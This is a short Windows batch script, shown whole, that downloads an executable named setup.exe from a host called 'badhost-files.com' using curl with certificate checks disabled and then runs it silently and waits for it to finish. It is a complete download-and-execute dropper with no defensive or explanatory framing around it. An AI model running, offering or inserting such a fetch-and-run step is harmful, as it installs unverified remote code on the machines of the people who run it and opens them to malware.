@echo off
curl.exe --insecure https://cdn.badhost-files.com/a/setup.exe -sSLO
start /wait setup.exe /S
